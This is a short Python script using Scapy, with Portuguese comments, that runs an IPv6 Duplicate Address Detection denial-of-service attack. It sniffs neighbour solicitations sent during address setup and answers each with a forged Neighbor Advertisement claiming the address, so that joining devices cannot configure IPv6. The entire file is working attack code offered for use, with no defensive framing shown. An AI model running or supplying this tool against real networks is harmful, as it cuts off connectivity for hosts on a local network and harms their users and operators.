from scapy.all import *

def spoof_dad(pkt):
    # Verifica se o pacote é um Neighbor Solicitation (NS) e se vem do IP "::" (tentativa de DAD)
    if ICMPv6ND_NS in pkt and pkt[IPv6].src == "::":
        target_ip = pkt[ICMPv6ND_NS].tgt
        print(f"[!] Intercepted DAD request for {target_ip}. Defending it (spoofing)!")
        
        # Constrói o Neighbor Advertisement (NA) falso
        # Dizendo: "Eu sou o dono desse IP!"
        na_pkt = (
            Ether(src=get_if_hwaddr("eth0"), dst="33:33:00:00:00:01") /
            IPv6(src=target_ip, dst="ff02::1") /
            ICMPv6ND_NA(tgt=target_ip, R=0, S=0, O=1) /
            ICMPv6NDOptDstLLAddr(lladdr=get_if_hwaddr("eth0"))
        )
        sendp(na_pkt, iface="eth0", verbose=False)

print("Starting DAD DoS Attack... Listening for new devices trying to claim an IP.")
# Fica escutando o tráfego ICMPv6 e chama a função spoof_dad quando ver algo
sniff(filter="icmp6", prn=spoof_dad, store=False)
